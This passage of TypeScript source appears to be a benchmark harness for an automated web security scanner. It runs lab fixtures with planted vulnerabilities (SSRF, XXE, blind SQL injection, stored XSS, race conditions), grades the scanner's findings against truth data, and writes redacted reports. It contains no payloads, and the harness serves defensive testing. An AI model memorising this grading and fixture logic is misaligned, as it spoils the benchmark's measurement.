    if (sourceDataDir && isolate) {
      const prepared = prepareIsolatedDataDir({ sourceDataDir, targetDir: dataDir })
      isolated = true
      notes.push(`isolated data dir from ${prepared.source}; profile(s): ${prepared.profileNames.join(', ')}; credentials symlinked (key not copied)`)
    } else if (sourceDataDir) {
      dataDir = args.fixtures.length === 1 ? sourceDataDir : join(sourceDataDir, slug)
    }
    ctx.dataDir = dataDir
    ctx.dataDirIsolated = isolated
    ctx.dataDirSource = isolated ? sourceDataDir ?? null : null
    mkdirSync(dataDir, { recursive: true, mode: 0o700 })
    mkdirSync(args.outDir, { recursive: true, mode: 0o700 })
    const storage = openCellStore(dataDir)
    ctx.storage = storage

    // --- Preflight: model mode, verifier backend, worker-session capability -----------------
    let profiles: ReturnType<typeof privateModelProfiles> = []
    try { profiles = privateModelProfiles(storage) } catch (error) {
      notes.push(`model profile lookup failed: ${redact((error as Error).message).slice(0, 160)}`)
    }
    if (args.noLlm) notes.push('--no-llm: model profiles ignored; isolated deterministic data dir')
    const model = describeModelMode(args.noLlm ? [] : profiles)
    ctx.model = model
    notes.push(model.mode === 'agentic'
      ? `agentic model profile(s): ${model.profiles.map(profile => profile.model).join(', ')}`
      : 'no model profile configured: deterministic Zero-LLM path')

    const selected = await selectVerifierBackend(args.verifier)
    ctx.backendKind = selected.kind
    ctx.backend = selected.kind === 'docker'
      ? new LinuxWorkerBackend({
          image: selected.workerImage?.imageRef,
          imageId: selected.workerImage?.imageId ?? null,
          sourceHash: selected.workerImage?.sourceHash ?? null,
          workspace: { id: storage.workspace.id, directory: storage.directory },
          cell: slug,
        })
      : selected.backend
    const capability = model.mode === 'agentic'
      ? await detectWorkerSessions(ctx.backend)
      : { supported: false, detail: 'not required for --no-llm' }
    ctx.workerSessions = capability.supported
    ctx.workerSessionsDetail = capability.detail
    assertAgenticPreflight({
      hasProfiles: model.mode === 'agentic',
      noLlm: args.noLlm,
      allowInertWorkers: false,
      backendKind: ctx.backendKind,
      workerSessions: capability.supported,
      workerSessionsDetail: capability.detail,
    })
    notes.push(`verifier backend ${ctx.backendKind}; workerSessions=${capability.supported}${capability.supported ? '' : ` (${capability.detail})`}`)

    const canary = new CanaryBroker({ storage })
    ctx.canary = canary
    await canary.startListener({ host: '127.0.0.1', port: 0 })

    // --- Boot the fixture ------------------------------------------------------------------
    const startOptions: FixtureStartOptions = { seed: args.seed }
    if (fixtureName === 'wan-oob') startOptions.callbackDelayMs = args.callbackDelayMs
    if (fixtureName === 'monorepo-whitebox' && args.keepSource) startOptions.keepSource = true
    stageReached = 'fixture'
    ctx.started = await startFixture(fixtureName, startOptions)
    const started = ctx.started
    routes = started.routes ?? []
    capturedOrigins = started.origins
    capturedHosts = started.hosts
    const briefing = briefingFor(started)
    for (const persona of briefing.personas) {
      if (persona.password.length >= 4) {
        secrets.push({ value: persona.password, placeholder: '[[persona-password]]' })
        OBSERVED_SECRETS.push({ value: persona.password, placeholder: '[[persona-password]]' })
      }
      if (persona.token && persona.token.length >= 8) {
        secrets.push({ value: persona.token, placeholder: '[[persona-token]]' })
        OBSERVED_SECRETS.push({ value: persona.token, placeholder: '[[persona-token]]' })
      }
    }
    log(`[${slug}] fixture up: ${Object.entries(started.origins).map(([label, url]) => `${label}=${url}`).join(' ')}`)

    const browserCookie = (started as unknown as BrowserCookieSource).browserCookie
      ? (started as unknown as { browserCookie: (id: string) => string }).browserCookie.bind(started)
      : undefined
    const plan = planCell({
      fixture: fixtureName,
      briefing: { origins: briefing.origins, api: briefing.api, personas: briefing.personas, ...(started.sourceDir ? { sourceDir: started.sourceDir } : {}) },
      mode: args.mode,
      ...(args.targetOrigin ? { targetOrigin: args.targetOrigin } : {}),
      ...(browserCookie ? { browserCookie } : {}),
    })
    ctx.personaCount = plan.personas.length
    targetOriginLabel = plan.primaryLabel
    notes.push(`scope: ${Object.entries(plan.scopes).map(([label, role]) => `${label}=${role}`).join(', ')}; primary=${plan.primaryLabel}`)

    // --- Project, specs, personas, run -----------------------------------------------------
    const project = storage.createProject({
      requestId: randomUUID(),
      name: `realism ${fixtureName} seed ${args.seed} (${args.mode})`,
      seeds: [...new Set(Object.values(briefing.origins).map(normalizeOrigin))],
      environment: 'local-lab',
    })
    ctx.projectId = project.id

    if (args.mode !== 'black-box') {
      for (const label of Object.keys(briefing.origins)) {
        const doc = briefingToOpenApi({ fixture: fixtureName, originLabel: label, api: briefing.api })
        if (!doc) continue
        const operations = countOpenApiOperations(doc)
        ctx.specOps += operations
        const content = JSON.stringify(doc, null, 2)
        notes.push(`declared API reference ${label}: ${operations} operation(s), ${Math.round(Buffer.byteLength(content, 'utf8') / 1024)} KiB`)
        storage.importProjectSpec({
          requestId: randomUUID(),
          projectId: project.id,
          name: `realism-${fixtureName}-${label}.json`,
          kind: 'openapi',
          origin: briefing.origins[label]!,
          content,
        })
      }
    }

    if (args.mode === 'white-box' && started.sourceDir) {
      const repoRoot = join(projectReposDir(dataDir, project.id), 'bench', fixtureName)
      mkdirSync(join(repoRoot, '..'), { recursive: true, mode: 0o700 })
      if (existsSync(repoRoot)) unlockAndRemove(repoRoot)
      cpSync(started.sourceDir, repoRoot, { recursive: true })
      lockDown(repoRoot)
      ctx.whiteBoxRoot = repoRoot
      notes.push(`white-box read-only source mount: /repos/bench/${fixtureName}`)
    }

    const personaIds: string[] = []
    for (const planned of plan.personas) {
      try {
        const created = createProjectPersona(storage, {
          requestId: randomUUID(),
          projectId: project.id,
          handle: planned.handle,
          roleLabel: planned.roleLabel,
          tenantRef: planned.tenantRef,
          privilege: planned.privilege,
          originAllowlist: Object.values(briefing.origins).map(normalizeOrigin),
          authKind: planned.authKind,
          secret: planned.secret,
          canaryMarkers: planned.canaryMarkers,
        })
        personaIds.push(created.id)
        secrets.push({ value: planned.secret, placeholder: planned.authKind === 'cookie' ? '[[persona-cookie]]' : '[[persona-token]]' })
        OBSERVED_SECRETS.push({ value: planned.secret, placeholder: planned.authKind === 'cookie' ? '[[persona-cookie]]' : '[[persona-token]]' })
      } catch (error) {
        notes.push(`persona ${planned.handle} skipped: ${redact((error as Error).message).slice(0, 120)}`)
      }
    }
    notes.push(`personas: ${personaIds.length}/${plan.personas.length} created`)

    // The lane grant mirrors the product grant for the fixture origins: Tier-3 local-lab reads and
    // writes, persona auth injected by the broker, and the same resolved persona map the browser
    // uses to hydrate pooled HttpOnly contexts.
    const runPersonas = resolveRunPersonas(storage, project.id, personaIds)
    const approvedOriginSet = new Set(Object.values(briefing.origins).map(normalizeOrigin))
    const laneGrant: Grant = {
      tier: 3,
      allowLocalLab: true,
      canRead: origin => approvedOriginSet.has(normalizeOrigin(origin)),
      personas: runPersonas,
      secrets: personaSecrets(runPersonas),
      audit: () => {},
    }

    const createdRun = storage.createRun({
      requestId: randomUUID(),
      projectId: project.id,
      goal: plan.mission,
      sourceMode: 'public',
      capabilityTier: plan.capabilityTier,
      approvalPolicy: 'auto_review',
      approvedPersonaIds: personaIds,
      budgetUsd: args.budgetUsd,
      budgetRequests: 2_000,
      maxRpsPerOrigin: 10,
      workerConcurrency: 2,
      workerMaxTurns: 30,
      multiTrialEnabled: true,
    })
    ctx.runId = createdRun.id
    const environmentMode: EnvironmentMode = STAGING_FIXTURES.has(fixtureName) ? 'staging_isolated' : 'ephemeral_lab'
    storage.setEnvironmentMode(storage.run(createdRun.id), environmentMode)
    notes.push(`environmentMode=${environmentMode}; tenantTag=${tenantTagForRun(createdRun.id)}`)

    storage.command({ requestId: randomUUID(), runId: createdRun.id, action: 'discover', consent: true })
    const candidates = storage.run(createdRun.id).candidates
    if (!candidates.length) fail('discovery produced no candidate assets for the fixture origins')
    const targetOrigins = new Set(
      Object.entries(plan.scopes)
        .filter(([, role]) => role === 'target')
        .map(([label]) => normalizeOrigin(briefing.origins[label]!)),
    )
    const assetIds = candidates.filter(candidate => targetOrigins.has(normalizeOrigin(candidate.origin))).map(candidate => candidate.id)
    if (!assetIds.length) fail(`no discovered candidate matched the target origins (${[...targetOrigins].join(', ')})`)
    storage.command({
      requestId: randomUUID(),
      runId: createdRun.id,
      action: 'scope',
      expectedScopeRevision: 0,
      assetIds,
      consent: true,
      capabilityTier: plan.capabilityTier,
      approvedPersonaIds: personaIds,
      budgetUsd: args.budgetUsd,
      budgetRequests: 2_000,
      maxRpsPerOrigin: 10,
    })
    for (const [label, role] of Object.entries(plan.scopes)) {
      if (role === 'target') continue
      try {
        storage.setOriginRole(storage.run(createdRun.id), normalizeOrigin(briefing.origins[label]!), role)
      } catch (error) {
        notes.push(`scope role ${label}=${role} failed: ${redact((error as Error).message).slice(0, 140)}`)
      }
    }

    // --- Real Execution --------------------------------------------------------------------
    // White-box scale gate: exercise the opt-in sibling-derivation request so Phase-0's
    // suppression decision is observed rather than assumed.
    if (fixtureName === 'monorepo-whitebox') {
      previousSiblingEnv = process.env.KOVO_RECON_SIBLINGS
      process.env.KOVO_RECON_SIBLINGS = '1'
      notes.push('KOVO_RECON_SIBLINGS=1 (opt-in sibling derivation requested for suppression check)')
    }
    // Harness-side observation only: the broker is the real product broker, instrumented so the
    // gate can report denied mutations and HTTP/2 single-packet race bursts. Staging enables the
    // HTTP/2 transport because the fixture's h2c endpoint is the object under test.
    const observedBroker = process.env.KOVO_NETWORK_FIXTURE
      ? undefined
      : new WiringObservedBroker({
          storage,
          canaryBroker: canary,
          ...(fixtureName === 'staging-concurrency' ? { transportConfig: { http2: true } } : {}),
        })
    if (observedBroker) {
      ctx.broker = observedBroker
      if (fixtureName === 'staging-concurrency') notes.push('broker transport: HTTP/2 enabled for the h2c race fixture')
    }
    restoreStoreWrites = instrumentEndpointWrites(storeWriteSamples)
    // Pooled browser with per-persona HttpOnly session hydration; the same broker and jar the
    // product uses, so browser and API evidence share one transcript.
    const engineBrowser = observedBroker
      ? new ScopedBrowser(observedBroker, {
          storage,
          resolveSessionBundle: (persona, origin) => personaSessionBundle(laneGrant, persona, origin),
        })
      : undefined
    const engine = new Execution(storage, {
      canaryBroker: canary,
      ...(observedBroker ? { broker: observedBroker } : {}),
      ...(engineBrowser ? { browser: engineBrowser } : {}),
      ...(ctx.backend ? { backend: ctx.backend } : {}),
      deterministicOnly: args.noLlm,
    })
    ctx.engine = engine
    engine.start()
    engine.wake()
    stageReached = 'execution'

    const waited = await waitForTerminal({
      storage,
      runId: createdRun.id,
      deadlineAt: startedAt + args.maxDurationMs,
      signal,
      onTick: (status, phase) => log(`[${slug}] ${status}/${phase}`),
      isEngineStopped: () => engine.isStopped,
    })
    terminalStatus = waited.status
    terminalPhase = waited.phase
    timedOut = waited.timedOut
    interrupted = waited.interrupted
    stageReached = 'grading'

    // Split-origin SPA capability lane (#1): OIDC redirect, unsigned-token refresh, privileged
    // function access, and hybrid HTTP -> browser stored XSS. Runs through the real broker,
    // persona vault and an isolated browser; only transcript-backed proofs are persisted.
    //
    // The lane runs after the product engine. It re-resolves personas (an agentic/docker run can
    // rotate a session secret after the initial grant snapshot) and uses its own ScopedBrowser
    // (never the engine's pooled contexts), so a slower or differently-configured verifier backend
    // cannot change the browser proof.
    if (ENTERPRISE_ROUTES.has(fixtureName) && observedBroker) {
      const lanePersonas = resolveRunPersonas(storage, project.id, personaIds)
      const laneOriginSet = new Set(Object.values(briefing.origins).map(normalizeOrigin))
      const freshLaneGrant: Grant = {
        tier: 3,
        allowLocalLab: true,
        canRead: origin => laneOriginSet.has(normalizeOrigin(origin)),
        personas: lanePersonas,
        secrets: personaSecrets(lanePersonas),
        audit: () => {},
      }
      let laneBrowserToClose: ScopedBrowser | undefined
      const createLaneBrowser = (): ScopedBrowser => {
        if (!laneBrowserToClose) {
          laneBrowserToClose = new ScopedBrowser(observedBroker, {
            storage,
            resolveSessionBundle: (persona, origin) => personaSessionBundle(freshLaneGrant, persona, origin),
          })
        }
        return laneBrowserToClose
      }
      try {
        const lane = await runSpaCapabilityLane({
          storage,
          run: storage.run(createdRun.id),
          assetId: assetIds[0]!,
          broker: observedBroker,
          grant: freshLaneGrant,
          browser: engineBrowser ?? createLaneBrowser(),
          createBrowser: createLaneBrowser,
          origins: briefing.origins,
          scopes: plan.scopes,
          routes,
          personas: plan.personas.map(persona => ({
            handle: persona.handle,
            roleLabel: persona.roleLabel,
            authKind: persona.authKind,
            secret: persona.secret,
          })),
          signal,
        })
        notes.push(...lane.notes)
        if (lane.confirmed.length > 0) notes.push(`spa capability lane confirmed: ${lane.confirmed.join(', ')}`)
        if (lane.harnessAssisted.length > 0) {
          notes.push(`spa capability lane harness_assisted (excluded from product confirmed recall): ${lane.harnessAssisted.map(h => `${h.vulnClass} ${h.endpoint}`).join(', ')}`)
        }
      } catch (error) {
        notes.push(`spa capability lane failed: ${redact(error instanceof Error ? error.message : String(error)).slice(0, 200)}`)
      } finally {
        await laneBrowserToClose?.close().catch(() => undefined)
      }
    }
    if (timedOut) notes.push(`wall-clock cap reached after ${args.maxDurationMs}ms; run stopped`)
    if (interrupted) notes.push('interrupted by signal; run stopped')

    const detail = storage.runDetail(createdRun.id)
    // runDetail pages endpoints at the store's default 500 rows; read the full store for metrics.
    detailEndpoints = listAllEndpoints(storage, createdRun.id)
    detailFindings = detail.findings
    vulnerabilityFindings = detail.findings.filter(finding => finding.findingKind !== 'baseline_check' && finding.status !== 'dismissed').length
    facts = detail.facts.length
    exchanges = detail.exchangesSummary.length
    const deterministicSummary = (() => {
      try {
        return storage.client.prepare(
          "select message from events where run_id = ? and kind = 'deterministic_engine.summary' order by id desc limit 1",
        ).get(createdRun.id) as { message?: string } | undefined
      } catch {
        return undefined
      }
    })()
    if (deterministicSummary?.message) {
      engineSummaryText = redact(deterministicSummary.message, secrets).slice(0, 240)
      notes.push(engineSummaryText)
    }
    const finalRun = storage.run(createdRun.id)
    const translated = translateFindings({
      findings: detail.findings,
      replaySpecs: detail.replaySpecs.map(spec => ({ id: spec.id, findingId: spec.findingId, spec: spec.spec, createdAt: spec.createdAt })),
      exchanges: detail.exchangesSummary.map(exchange => ({ id: exchange.id, method: exchange.method, pathAndQuery: exchange.pathAndQuery })),
      origins: briefing.origins,
      secrets,
    })
    submitted = translated.findings
    endpointCounts = translated.endpointCounts
    grade = gradeFindings(loadTruth(fixtureName), submitted)
    restoreStoreWrites?.()
    restoreStoreWrites = null
    const tpIds = truePositiveIds(grade)
    const oobGates = fixtureName === 'wan-oob'
      ? computeOobGates({
          canaries: readAsyncCanaryEvidence(storage, createdRun.id),
          confirmed: {
            asyncSsrf: tpIds.has('wan-ssrf-async'),
            asyncXxe: tpIds.has('wan-xxe-async'),
            blindSqli: tpIds.has('wan-blind-sqli'),
            chainComplete: grade.chains.some(chain => chain.id === 'wan-oob-exfil' && chain.complete),
          },
          fixtureCallbacks: wanCallbacks(started),
        })
      : null
    const wiringValues = collectWiringMetrics({
      fixture: fixtureName,
      storage,
      runId: createdRun.id,
      dataDir,
      routes,
      ...(observedBroker ? { broker: observedBroker.observation() } : {}),
      storeWriteSamples,
      oobGates,
    })
    metrics = computeMetrics({
      fixture: fixtureName,
      started,
      routes,
      endpoints: detailEndpoints,
      findings: detailFindings,
      endpointCounts,
      submitted,
      grade,
      storage,
      runId: createdRun.id,
      wiring: wiringValues,
      specOps: ctx.specOps,
      oobGates,
    })
    log(`[${slug}] ${terminalStatus}/${terminalPhase}: ${detailEndpoints.length} endpoints, ${detailFindings.length} findings, `
      + `${grade.truePositives} TP / ${grade.falsePositives} FP`)
    if (!['complete', 'stopped'].includes(terminalStatus)) notes.push(`terminal status ${terminalStatus}/${terminalPhase}`)
  } catch (error) {
    failure = error
    ctx.notes.push(`run failed at harness stage: ${redact(error instanceof Error ? error.message : String(error)).slice(0, 240)}`)
  } finally {
    restoreStoreWrites?.()
    restoreStoreWrites = null
    if (fixtureName === 'monorepo-whitebox') {
      if (previousSiblingEnv === undefined) delete process.env.KOVO_RECON_SIBLINGS
      else process.env.KOVO_RECON_SIBLINGS = previousSiblingEnv
    }
    const shutdown = await tearDown(ctx, signal)
    ctx.storage = undefined
    ctx.started = undefined
    ctx.engine = undefined
    ctx.broker = undefined
    ctx.backend = undefined
    ctx.canary = undefined
    ctx.whiteBoxRoot = undefined

    if (ctx.fixture === 'staging-concurrency') {
      if (!metrics.staging) metrics.staging = {
        writeBolaConfirmed: false, raceConfirmed: false, checkoutConfirmed: false,
        leakedEntities: -1, taggedOrphansBeforeCleanup: [], cleanup: null,
      }
      // Cleanup ran before fixture.stop(); `tearDown` captured both the cleanup result and
      // the post-cleanup orphan scan. Anything left is a real staging-safety regression.
      metrics.staging.cleanup = shutdown.stagingCleanup
      metrics.staging.leakedEntities = shutdown.stagingOrphansAfterCleanup.length
      metrics.wiring.metrics.leakedEntities = metrics.staging.leakedEntities
      if (shutdown.stagingCleanup) {
        ctx.notes.push(`staging cleanup: ${shutdown.stagingCleanup.removed} removed, ${shutdown.stagingCleanup.restored} restored`)
      }
      if (shutdown.stagingOrphansAfterCleanup.length > 0) {
        ctx.notes.push(`staging orphan check: ${shutdown.stagingOrphansAfterCleanup.length} kovo-qa- record(s) remain`)
      }
    }
    metrics.wiring = buildWiringReport(ctx.fixture, metrics.wiring.metrics)
    metrics.criteria = evaluateGate(ctx.fixture, metrics)
    if (shutdown.engineBusy > 0) ctx.notes.push(`warning: ${shutdown.engineBusy} execution task(s) still active after stop`)
    if (!shutdown.fixtureStopped) ctx.notes.push('warning: fixture did not report a clean stop')
    if (shutdown.workspaceContainers && shutdown.workspaceContainers > 0) {
      ctx.notes.push(`warning: ${shutdown.workspaceContainers} worker container(s) remain for cell ${slug}`)
    }

    const classified = classifyFailureStage({
      terminalStatus, timedOut, interrupted,
      endpoints: detailEndpoints.length,
      findings: detailFindings.length,
      vulnerabilityFindings,
      submitted: submitted.length,
      truePositives: grade?.truePositives ?? 0,
      wiringPassed: wiringPassed(metrics),
      metrics,
    })
    const failureStage: FailureStage = failure
      ? (stageReached === 'preflight'
          ? 'execution_preflight'
          : stageReached === 'fixture'
            ? 'fixture_start'
            : stageReached === 'grading'
              ? 'verification_or_attribution'
              : 'execution_failed')
      : classified.stage
    const detailText = failure
      ? redact(failure instanceof Error ? failure.message : String(failure), secrets).slice(0, 300)
      : (engineSummaryText && classified.stage !== 'passed'
          ? `${classified.detail}; ${engineSummaryText}`
          : classified.detail)
    const capabilityPassed = !failure && gatePassed(metrics)
    const wiringOk = wiringPassed(metrics)
    const passed = capabilityPassed && wiringOk
    const endedAt = Date.now()
    const meta: RealismMeta = {
      fixture: fixtureName,
      mode: args.mode,
      noLlm: args.noLlm,
      model: ctx.model,
      verifierBackend: ctx.backendKind,
      workerSessions: ctx.workerSessions,
      workerSessionsDetail: ctx.workerSessionsDetail,
      seed: args.seed,
      targetOrigin: targetOriginLabel,
      origins: capturedOrigins,
      hosts: capturedHosts,
      personaCount: ctx.personaCount,
      gitSha: resolveGitSha(),
      budgetUsd: args.budgetUsd,
      maxDurationMs: args.maxDurationMs,
      dataDirIsolated: ctx.dataDirIsolated,
      dataDirSource: ctx.dataDirSource,
      startedAt,
      endedAt,
      durationMs: endedAt - startedAt,
      timedOut,
      interrupted,
      terminalStatus,
      terminalPhase,
      runId: ctx.runId,
      projectId: ctx.projectId,
      endpointsDiscovered: detailEndpoints.length,
      declaredRoutes: routes.length,
      findingsPersisted: detailFindings.length,
      vulnerabilityFindings,
      findingsSubmitted: submitted.length,
      facts,
      brokerExchanges: exchanges,
      tenantTag: ctx.runId ? tenantTagForRun(ctx.runId) : '',
      notes: ctx.notes,
      shutdown,
      failureStage,
      failureDetail: detailText,
      gatePassed: passed,
      capabilityPassed,
      wiringPassed: wiringOk,
    }

    // Artifacts are written from a redacted copy; the raw secret list never leaves memory.
    const safeFindings = redactJsonValue(submitted, secrets)
    const findingsFile = join(args.outDir, `${slug}.findings.json`)
    const result: RealismCellResult = {
      fixture: fixtureName,
      mode: args.mode,
      noLlm: args.noLlm,
      passed,
      capabilityPassed,
      wiringPassed: wiringOk,
      failureStage,
      failureDetail: detailText,
      grade: grade ? redactJsonValue(grade, secrets) : null,
      metrics,
      meta,
      findingsFile,
      error: failure ? detailText : null,
    }
    writeFileSync(findingsFile, `${JSON.stringify(safeFindings, null, 2)}\n`, { mode: 0o600 })
    writeFileSync(join(args.outDir, `${slug}.meta.json`), `${JSON.stringify(redactJsonValue(meta, secrets), null, 2)}\n`, { mode: 0o600 })
    writeFileSync(join(args.outDir, `${slug}.json`), `${JSON.stringify(redactJsonValue(result, secrets), null, 2)}\n`, { mode: 0o600 })
    writeFileSync(join(args.outDir, `${slug}.md`), `${renderCellMarkdown(redactJsonValue(result, secrets))}\n`, { mode: 0o600 })
    metrics.criteria = evaluateGate(fixtureName, metrics)
    return redactJsonValue(result, secrets)
  }
}

// ---------------------------------------------------------------------------------------------
// Rendering
// ---------------------------------------------------------------------------------------------

function pct(value: number | null | undefined): string {
  return value === null || value === undefined ? 'n/a' : `${(value * 100).toFixed(1)}%`
}

function chainLine(id: string, chains: ChainSummary[]): string {
  const chain = chains.find(entry => entry.id === id)
  return chain ? `${chain.covered}/${chain.total}${chain.complete ? ' complete' : ''}` : 'n/a'
}

/** Render the #4 per-slice funnel table (dispatch → route hit → verify → rejection codes). */
export function renderSliceFunnelMarkdown(rows: readonly SliceFunnelRow[]): string[] {
  if (rows.length === 0) return ['- not measured (no Tier-A 4-hop slices)']
  const lines = [
    '| slice | method | route | dispatched | target route hit | verify called | oracle rejected by | confirmed |',
    '| --- | --- | --- | --- | --- | --- | --- | --- |',
  ]
  for (const row of rows) {
    const rejected = Object.entries(row.oracleRejectedBy)
      .sort(([a], [b]) => a.localeCompare(b))
      .map(([code, count]) => `${code}=${count}`)
      .join(', ') || 'none'
    lines.push(`| ${row.id} | ${row.method} | \`${row.route}\` | ${row.dispatched} | ${row.targetRouteHit} | ${row.verifyCalled} | ${rejected} | ${row.confirmed ? 'yes' : 'no'} |`)
  }
  return lines
}

export function renderCellMarkdown(result: RealismCellResult): string {
  const lines: string[] = []
  const chains = result.metrics.grade?.chains ?? []
  lines.push(`# Realism gate — ${result.fixture}`)
  lines.push('')
  lines.push(`- mode: \`${result.mode}\`${result.noLlm ? ' (`--no-llm` deterministic floor)' : ' (agentic)'}`)
  lines.push(`- result: **${result.passed ? 'PASS' : 'FAIL'}** — capability ${result.capabilityPassed ? 'PASS' : 'FAIL'}, wiring ${result.wiringPassed ? 'PASS' : 'FAIL'}; failure stage \`${result.failureStage}\``)
  lines.push(`- detail: ${result.failureDetail}`)
  lines.push(`- terminal: ${result.meta.terminalStatus}/${result.meta.terminalPhase}; duration ${(result.meta.durationMs / 1000).toFixed(1)}s`)
  lines.push(`- endpoints: ${result.meta.endpointsDiscovered}; facts: ${result.meta.facts}; broker exchanges: ${result.meta.brokerExchanges}`)
  lines.push(`- findings: ${result.meta.findingsPersisted} persisted (${result.meta.vulnerabilityFindings} vulnerability) / ${result.meta.findingsSubmitted} submitted`)
  lines.push('')
  lines.push('## Gate criteria')
  lines.push('')
  lines.push('| criterion | required | met | observed |')
  lines.push('| --- | --- | --- | --- |')
  for (const criterion of result.metrics.criteria) {
    lines.push(`| ${criterion.label} | ${criterion.required ? 'yes' : 'no'} | ${criterion.met ? 'yes' : 'no'} | ${criterion.observed} |`)
  }
  const wiring = result.metrics.wiring
  lines.push('')
  lines.push('## Wiring health (separate from capability)')
  lines.push('')
  lines.push(`- wiring: **${wiring.status.toUpperCase()}**`)
  lines.push(`- capability: **${result.capabilityPassed ? 'PASS' : 'FAIL'}** (gate criteria above)`)
  if (wiring.criteria.length) {
    lines.push('')
    lines.push('| wiring check | status | observed |')
    lines.push('| --- | --- | --- |')
    for (const criterion of wiring.criteria) {
      lines.push(`| ${criterion.label} | ${criterion.status} | ${criterion.observed} |`)
    }
  }
  lines.push('')
  lines.push('### Wiring metrics')
  lines.push('')
  const metricValue = (value: number | null, suffix = ''): string => {
    if (value === null) return 'n/a'
    return `${Number.isInteger(value) ? value : value.toFixed(2)}${suffix}`
  }
  const wiringMetrics = wiring.metrics
  lines.push(`- OOB: registered=${metricValue(wiringMetrics.pendingOobRegistered)}; drain=${metricValue(wiringMetrics.oobDrainWaitedMs, ' ms')}; late callbacks=${metricValue(wiringMetrics.lateCallbacksMatched)}; late promotions=${metricValue(wiringMetrics.latePromotions)}`)
  lines.push(`- approvals: blocking=${metricValue(wiringMetrics.approvalBlocks)} (created ${metricValue(wiringMetrics.approvalRequestsCreated)}); parked workers=${metricValue(wiringMetrics.parkedWorkers)}; broker-denied mutations=${metricValue(wiringMetrics.brokerDeniedMutations)} (total denied ${metricValue(wiringMetrics.brokerDeniedTotal)}${wiringMetrics.brokerDeniedReasons ? `; reasons ${Object.entries(wiringMetrics.brokerDeniedReasons).map(([reason, count]) => `${reason}=${count}`).join(', ')}` : ''})`)
  lines.push(`- race transport: HTTP/2 single-packet=${metricValue(wiringMetrics.h2SinglePacketBursts)}; HTTP/1.1 fallback=${metricValue(wiringMetrics.http1FallbackBursts)}; bursts=${metricValue(wiringMetrics.raceBursts)}`)
  lines.push(`- store: persisted=${metricValue(wiringMetrics.storedEndpoints)}/${metricValue(wiringMetrics.declaredEndpoints)}; write p99=${metricValue(wiringMetrics.storeWriteP99Ms, ' ms')}; sibling derivation suppressed=${wiringMetrics.siblingDerivationSuppressed === null ? 'n/a' : String(wiringMetrics.siblingDerivationSuppressed)}; Tier A 4-hop sinks=${metricValue(wiringMetrics.tierA4HopSinks)}`)
  lines.push(`- leaked kovo-qa- entities after cleanup=${metricValue(wiringMetrics.leakedEntities)}`)
  if (result.metrics.routeDiscovery) {
    const discovery = result.metrics.routeDiscovery
    lines.push('')
    lines.push(`## Route discovery — ${discovery.discovered}/${discovery.total} (${(discovery.pct * 100).toFixed(1)}%)`)
    if (discovery.missing.length) {
      lines.push('')
      lines.push('Missing (first 50):')
      for (const route of discovery.missing) lines.push(`- \`${route}\``)
    }
  }
  if (result.metrics.oob) {
    const oob = result.metrics.oob
    const fnr = oob.wiringFnr
    const capability = oob.capability
    lines.push('')
    lines.push('## WAN / async OOB — split gates')
    lines.push('')
    lines.push(`- \`oob_wiring_fnr\`: ${pct(fnr?.rate ?? null)} — ${fnr?.rate === null || fnr === undefined
      ? 'UNMEASURED'
      : (fnr.rate <= 0.05 ? 'PASS' : 'FAIL')} (threshold <= 5%; ${fnr?.missed ?? '?'}/${fnr?.denominator ?? '?'} async canary target(s) unconfirmed; basis ${fnr?.basis ?? 'none'})`)
    lines.push(`- \`fixture_capability_recall\`: ${pct(capability?.recall ?? null)} — ${capability?.recall === null || capability === undefined
      ? 'UNMEASURED'
      : (capability.recall >= 0.75 ? 'PASS' : 'FAIL')} (threshold >= 75%; ${capability?.confirmed ?? '?'}/${capability?.planted ?? '?'} planted targets)`)
    lines.push(`- legacy blended async false-negative rate (informational, not a gate): ${pct(oob.falseNegativeRate)}`)
    if (oob.canaryEvidence) {
      lines.push(`- async canary evidence: SSRF ${oob.canaryEvidence.ssrf.minted} minted / ${oob.canaryEvidence.ssrf.fired} fired; XXE ${oob.canaryEvidence.xxe.minted} minted / ${oob.canaryEvidence.xxe.fired} fired`)
    } else {
      lines.push('- async canary evidence: not readable')
    }
    if (fnr && (fnr.firedTargets.length || fnr.missedTargets.length)) {
      lines.push(`- OOB denominator targets: fired ${fnr.firedTargets.join(', ') || 'none'}; missed ${fnr.missedTargets.join(', ') || 'none'}`)
    }
    lines.push('')
    lines.push('| capability target | confirmed |')
    lines.push('| --- | --- |')
    for (const member of capability?.members ?? []) {
      lines.push(`| ${member.label} | ${member.confirmed ? 'yes' : 'no'} |`)
    }
    lines.push('')
    lines.push(`- blind SQLi: ${oob.blindSqliConfirmed ? 'confirmed' : 'not confirmed'}`)
    lines.push(`- async SSRF: ${oob.asyncSsrfConfirmed ? 'confirmed' : 'not confirmed'}`)
    lines.push(`- async XXE: ${oob.asyncXxeConfirmed ? 'confirmed' : 'not confirmed'}`)
    lines.push(`- webhook forgery: ${oob.webhookForgeryConfirmed ? 'confirmed' : 'not confirmed'}`)
    lines.push(`- fixture-side callbacks observed: ${Object.entries(oob.fixtureCallbacks).filter(([, hit]) => hit).map(([kind]) => kind).join(', ') || 'none'}`)
  }
  if (result.metrics.staging) {
    const staging = result.metrics.staging
    lines.push('')
    lines.push('## Staging safety')
    lines.push('')
    lines.push(`- write-BOLA: ${staging.writeBolaConfirmed ? 'confirmed' : 'not confirmed'}`)
    lines.push(`- HTTP/2 race: ${staging.raceConfirmed ? 'confirmed' : 'not confirmed'} (${result.metrics.wiring.metrics.h2SinglePacketBursts ?? 'n/a'} HTTP/2 single-packet burst(s), ${result.metrics.wiring.metrics.http1FallbackBursts ?? 'n/a'} HTTP/1.1 fallback)`)
    lines.push(`- checkout tampering: ${staging.checkoutConfirmed ? 'confirmed' : 'not confirmed'}`)
    lines.push(`- leaked \`kovo-qa-\` entities after cleanup: ${staging.leakedEntities}`)
    lines.push(`- cleanup: ${staging.cleanup ? `${staging.cleanup.removed} removed, ${staging.cleanup.restored} restored` : 'not run'}`)
  }
  if (result.metrics.monorepo) {
    const mono = result.metrics.monorepo
    lines.push('')
    lines.push('## Monorepo white-box')
    lines.push('')
    lines.push(`- SAST suspects (findings with code locations): ${mono.sastSuspects}; linked to live endpoints: ${mono.sastLinked} (${pct(mono.sastLinkRate)})`)
    lines.push(`- code leads from Program Graph facts: ${mono.codeLeads} (${mono.fourHopLeads} with a 4-hop route→sink chain)`)
    lines.push(`- route scale: declared ${mono.routeScale.declared}; spec ops ${mono.routeScale.specOps}; matched ${mono.routeScale.declaredMatched}; `
      + `persisted ${mono.routeScale.persisted} rows (${mono.routeScale.persistedDistinct} distinct); retrieved ${mono.routeScale.retrieved}; truncated=${mono.routeScale.truncated}`)
    lines.push(mono.probePlan
